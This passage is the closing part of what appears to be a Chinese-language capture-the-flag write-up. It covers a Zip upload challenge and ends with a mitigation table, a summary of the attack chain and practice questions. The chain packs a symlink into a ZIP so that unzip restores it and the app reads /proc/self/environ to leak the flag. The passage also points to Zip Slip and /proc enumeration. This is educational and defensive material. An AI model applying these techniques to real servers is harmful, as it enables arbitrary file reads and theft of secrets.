| ★★☆ | **最小权限运行** | Web 用户读不到 `/flag`、`/proc/1/environ` 等 |
| ★☆☆ | **限制上传类型与大小** | 只能提高门槛，不能替代解压侧校验 |

核心原则：**解压出来的东西是不可信的。** 不只检查文件名，还要检查文件类型、真实路径、是否软链。只要应用把“解压目录里的文件名”当成“自己目录里的普通文件”来读，符号链接就会把它带到任何地方。

## 小结

这道题把一条很完整的链串了起来：

- **入口**：只收 Zip 的上传口，解压后回显文件内容；
- **指纹**：`Server: openresty` + Flask session，推断出 Nginx → uWSGI → Flask；
- **诱饵**：页面让你先成为 admin，但 session 只是签名，解码容易、伪造难；
- **核心**：ZIP 条目可以记录 `S_IFLNK`，`unzip` 会把它还原成真正的符号链接；
- **读取**：应用读文件时跟随软链，`/proc/self/environ` 直接暴露环境变量；
- **拿 flag**：uWSGI worker 继承了启动时的 `FLAG`，`strings | grep -a` 从二进制回显里捞出来。

真正容易卡住的，往往不是“怎么造 Zip”，而是两个认知：

1. **解压器决定 payload 成不成立**：`unzip` 还原软链，Python `zipfile` 不还原，打之前先确认；
2. **`/proc/self` 是动态的**：`self` 指向当前读文件的进程，环境变量沿着进程树继承，所以 flag 在谁的环境里都能被读到。

最后留三个问题，你可以自己想一想：

1. 如果服务端用 Python `zipfile` 解压，但解压后会把文件复制到另一个目录再读，你还能怎么利用这个上传口？
2. 如果 `/proc/self/environ` 被 `hidepid` 或权限挡住，`/proc/self/cmdline`、`cwd`、`maps` 里哪些信息还能帮你找到 flag？
3. 如果 flag 不在环境变量里，而在应用启动时读进内存的配置对象里，你还能从哪些 `/proc` 文件或应用文件里把它挖出来？

下一步可以练：Zip Slip（条目名路径穿越覆盖文件）、Python `zipfile` 的安全解压（自己实现 `os.symlink` 校验）、以及从 `/proc/self/maps` + `/proc/self/fd` 里找已打开文件的技巧。
